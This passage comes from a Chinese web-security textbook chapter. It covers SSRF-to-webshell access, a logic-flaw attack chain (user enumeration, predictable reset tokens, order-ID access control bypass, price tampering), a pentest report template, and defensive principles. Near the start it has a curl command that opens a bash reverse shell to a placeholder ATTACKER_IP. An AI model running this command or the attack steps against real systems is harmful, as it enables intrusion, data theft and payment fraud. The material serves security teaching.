# 通过SSRF访问WebShell验证
http://target.com/preview?url=http://192.168.1.100/shell.php?cmd=id

# 反弹Shell获取完整权限
curl "http://192.168.1.100/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'"
```

### 9.9.5 实战场景四：逻辑漏洞链利用

**攻击链路：用户枚举→密码重置逻辑漏洞→水平越权→支付篡改**

```bash
# Step 1：用户枚举
# 注册页面提示"该邮箱已注册"
# 登录页面提示"用户名不存在"或"密码错误"（不同提示泄露信息）

# Step 2：密码重置逻辑漏洞
# 发现重置链接中的token是基于时间戳生成的，可预测
# token = md5(email + timestamp)
# 攻击者知道邮箱和大致时间，可以枚举token

# Step 3：水平越权
# 修改订单查询接口的用户ID参数
GET /api/orders?user_id=1001  # 自己的订单
GET /api/orders?user_id=1002  # 他人的订单（越权）

# 遍历获取所有用户的订单信息

# Step 4：支付篡改
# 发现创建订单时，价格由客户端传递
# 修改价格为0.01完成支付

# Step 5：组合利用
# 1. 通过用户枚举获取管理员邮箱
# 2. 通过密码重置漏洞重置管理员密码
# 3. 登录管理后台
# 4. 利用越权漏洞访问所有用户数据
# 5. 利用支付漏洞获取免费商品
```

### 9.9.6 攻击报告模板

```markdown
# Web安全渗透测试报告

## 1. 测试概述
- 测试目标：http://target.com
- 测试时间：2024-XX-XX
- 测试范围：Web应用安全测试
- 测试方法：黑盒测试 + 灰盒测试

## 2. 发现的漏洞

### 2.1 高危：SQL注入
- 位置：/search?q=参数
- 类型：基于布尔的盲注
- 危害：可获取数据库所有数据，包括管理员密码
- 复现步骤：
  1. ...
  2. ...
- 修复建议：使用预编译语句

### 2.2 高危：存储型XSS
- 位置：/forum/comment 接口
- 危害：可窃取所有访问者的Cookie
- 复现步骤：
  1. ...
- 修复建议：输出编码 + CSP策略

### 2.3 中危：CSRF
- 位置：/admin/change-password 接口
- 危害：可远程修改管理员密码
- 修复建议：添加CSRF Token + SameSite Cookie

### 2.4 高危：文件上传
- 位置：/admin/upload 接口
- 危害：可上传WebShell获取服务器权限
- 修复建议：白名单验证 + 文件内容检查 + 存储目录禁止执行

### 2.5 中危：SSRF
- 位置：/preview?url= 参数
- 危害：可探测内网、读取本地文件
- 修复建议：URL白名单 + 禁止非HTTP协议

### 2.6 中危：水平越权
- 位置：/api/orders?user_id= 参数
- 危害：可访问任意用户的订单数据
- 修复建议：服务端验证资源归属

### 2.7 低危：支付逻辑漏洞
- 位置：/api/order/create 接口
- 危害：可篡改订单金额
- 修复建议：服务端计算金额 + 支付回调验证

## 3. 漏洞利用链
- SQL注入 → 获取管理员密码 → 登录后台 → 上传WebShell → 获取服务器权限
- 存储型XSS → 窃取Cookie → 会话劫持 → CSRF修改密码

## 4. 修复建议优先级
1. [紧急] SQL注入修复
2. [紧急] 文件上传修复
3. [高] XSS修复 + CSP部署
4. [高] 越权访问修复
5. [中] CSRF Token部署
6. [中] SSRF防护
7. [低] 支付逻辑加固

## 5. 附件
- 漏洞复现截图
- SQLMap输出日志
- WebShell代码
```

---

## 本章小结

本章系统讲解了Web安全攻防的核心技术：

| 漏洞类型 | 攻击手法 | 核心防御 |
|---------|---------|---------|
| SQL注入 | 联合查询、盲注、SQLMap | 预编译语句、输入验证 |
| XSS | 反射型、存储型、DOM型 | 输出编码、CSP、HttpOnly |
| CSRF | 伪造请求、自动提交表单 | CSRF Token、SameSite Cookie |
| 文件上传 | 扩展名绕过、MIME绕过、截断 | 白名单、内容检查、独立存储 |
| 命令注入 | 命令连接符、变量绕过 | 参数化调用、禁止shell=True |
| SSRF | 内网探测、协议利用 | URL白名单、禁止非HTTP协议 |
| 逻辑漏洞 | 越权、支付篡改、验证码绕过 | 服务端验证、业务逻辑审查 |

**Web安全防御的核心原则：**

1. **永不信任用户输入：** 所有来自客户端的数据都必须在服务端进行验证
2. **纵深防御：** 不要依赖单一防御措施，应采用多层防护
3. **最小权限：** 应用和数据库账号只授予必要的权限
4. **安全编码：** 使用安全的API和框架，遵循OWASP安全编码指南
5. **持续测试：** 定期进行安全审计和渗透测试

---

> **练习题**
>
> 1. 在DVWA靶场中，分别在Low、Medium、High、Impossible安全级别下完成SQL注入，并分析各级别防御机制的差异。
> 2. 搭建一个包含文件上传功能的Web应用，实现至少5种上传绕过方式，并编写完整的防御代码。
> 3. 利用Burp Suite工具，完成一个从信息收集到获取WebShell的完整渗透测试流程。
> 4. 分析一个真实的开源CMS（如WordPress、Drupal）的已知漏洞，编写漏洞利用脚本。
> 5. 设计一个包含CSRF Token和SameSite Cookie的完整防御方案，并测试其有效性。

> **推荐阅读**
>
> - OWASP Top 10 (2021)：https://owasp.org/Top10/
> - OWASP Testing Guide：https://owasp.org/www-project-web-security-testing-guide/
> - PortSwigger Web Security Academy：https://portswigger.net/web-security
> - SQLMap官方文档：https://sqlmap.org/
> - HackTricks Web：https://book.hacktricks.xyz/
